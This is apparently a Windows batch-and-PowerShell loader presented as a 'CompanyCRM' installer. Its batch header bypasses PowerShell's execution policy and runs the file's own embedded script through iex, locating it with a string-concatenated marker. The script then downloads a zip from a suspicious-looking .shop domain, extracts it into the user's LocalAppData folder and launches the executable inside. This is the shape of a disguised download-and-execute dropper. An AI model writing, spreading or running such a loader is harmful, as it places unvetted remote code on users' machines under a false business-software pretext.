@echo off
powershell -NoProfile -ExecutionPolicy Bypass -Command "iex ((Get-Content -LiteralPath '%~f0' -Raw) -split ('###SCRIPT'+'###'))[1]"
pause
exit /b

###SCRIPT###
$ErrorActionPreference = "Stop"
$ProgressPreference = "SilentlyContinue"

# ===== SETTINGS =====
$ZipUrl  = "https://driveme2026.shop/jLAyh71MUCzd/xBJJmiyVtzxp/Favia-x64-3.1.4.zip"   # your archive link
$ExeName = "FaviaSetup.exe"                                 # exe name inside the archive
$Update  = $false                                    # set $true to force re-download
# ====================

$AppDir = Join-Path $env:LOCALAPPDATA "CompanyCRM"
New-Item -ItemType Directory -Force -Path $AppDir | Out-Null

$Exe = Get-ChildItem $AppDir -Filter $ExeName -Recurse -ErrorAction SilentlyContinue | Select-Object -First 1

if (-not $Exe -or $Update) {
    Write-Host "Downloading CRM..."
    $Zip = Join-Path $env:TEMP "crm-win.zip"
    Invoke-WebRequest -Uri $ZipUrl -OutFile $Zip -UseBasicParsing

    Write-Host "Extracting..."
    Get-ChildItem $AppDir | Remove-Item -Recurse -Force
    Expand-Archive -Path $Zip -DestinationPath $AppDir -Force
    Remove-Item $Zip -Force

    $Exe = Get-ChildItem $AppDir -Filter $ExeName -Recurse | Select-Object -First 1
    if (-not $Exe) { throw "$ExeName not found in archive" }
}

Write-Host "Starting CRM..."
Start-Process -FilePath $Exe.FullName -WorkingDirectory $Exe.DirectoryName